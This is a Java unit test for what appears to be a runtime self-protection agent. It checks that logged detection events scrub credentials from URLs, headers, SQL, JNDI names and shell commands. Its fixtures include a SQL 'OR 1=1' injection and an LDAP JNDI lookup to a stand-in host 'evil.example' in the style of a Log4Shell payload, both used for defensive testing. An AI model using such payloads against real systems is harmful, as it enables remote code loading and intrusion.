package io.ohmyrasp.agent.log;

import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import io.ohmyrasp.agent.model.Detection;
import io.ohmyrasp.agent.model.RequestContext;
import io.ohmyrasp.agent.runtime.ShirudoDefaults;
import java.io.ByteArrayOutputStream;
import java.io.PrintStream;
import java.nio.charset.StandardCharsets;
import java.time.Instant;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import org.junit.jupiter.api.Test;

/**
 * Verifies unified {@link io.ohmyrasp.agent.redact.EventRedactor} scrubbing on the primary
 * {@link JsonEventLogger} output: Referer URL credentials, rule messages without a request body,
 * SQL literal passwords, JNDI URL credentials, and OS command secrets.
 */
final class EventRedactionTest {

  @Test
  void primaryJsonEventRedactsRefererUriMessageSqlJndiAndCommandSecrets() {
    ByteArrayOutputStream stdout = new ByteArrayOutputStream();
    ByteArrayOutputStream stderr = new ByteArrayOutputStream();
    JsonEventLogger logger =
        JsonEventLogger.newForTesting(
            ShirudoDefaults.absent(),
            "stdout",
            0,
            true,
            new PrintStream(stdout, true, StandardCharsets.UTF_8),
            new PrintStream(stderr, true, StandardCharsets.UTF_8));

    Map<String, String> headers = new LinkedHashMap<>();
    headers.put("Referer", "https://alice:s3cr3t@example.com/dashboard?token=ref_tok");
    headers.put("Authorization", "Bearer top_secret_jwt");
    headers.put("X-Api-Key", "api_secret_value");
    headers.put("Cookie", "session=cookie_secret");

    RequestContext request =
        new RequestContext(
            "GET",
            "https://uriuser:uripass@example.com/search",
            "next=https://q_user:q_pass@cb.example/x&password=q_secret",
            Map.of("next", List.of("https://p_user:p_pass@cb.example/p")),
            headers,
            "");

    Map<String, String> details = new LinkedHashMap<>();
    details.put("query", "CREATE USER 'u'@'%' IDENTIFIED BY 'sql_secret_pw'; SELECT 1 FROM dual WHERE password = 'where_pw' OR 1=1");
    details.put("command", "AWS_SECRET_ACCESS_KEY=aws_sec_val mysql -u root -pmysql_pw --password=flag_pw https://c_user:c_pass@host/");
    details.put("name", "ldap://jndi_user:jndi_pass@evil.example:389/Exploit");

    Detection detection =
        new Detection(
            Instant.parse("2026-01-01T00:00:00Z"),
            "sql",
            "sql_policy",
            "block",
            95,
            "Blocked access via https://msg_user:msg_pass@example.com/ with PASSWORD 'msg_sql_pw'",
            request,
            details);

    logger.log(detection);

    String json = stdout.toString(StandardCharsets.UTF_8);
    for (String secret :
        new String[] {
          "s3cr3t",
          "ref_tok",
          "top_secret_jwt",
          "api_secret_value",
          "cookie_secret",
          "uripass",
          "q_pass",
          "q_secret",
          "p_pass",
          "sql_secret_pw",
          "where_pw",
          "aws_sec_val",
          "mysql_pw",
          "flag_pw",
          "c_pass",
          "jndi_pass",
          "msg_pass",
          "msg_sql_pw",
        }) {
      assertFalse(json.contains(secret), "secret leaked into primary JSON event: " + secret + "\n" + json);
    }

    // Investigation structure remains intact.
    assertTrue(json.contains("https://[redacted]@example.com/dashboard?token=[redacted]"), json);
    assertTrue(json.contains("IDENTIFIED BY '[redacted]'"), json);
    assertTrue(json.contains("OR 1=1"), json);
    assertTrue(json.contains("AWS_SECRET_ACCESS_KEY=[redacted]"), json);
    assertTrue(json.contains("-p[redacted]"), json);
    assertTrue(json.contains("--password=[redacted]"), json);
    assertTrue(json.contains("ldap://[redacted]@evil.example:389/Exploit"), json);
  }
}
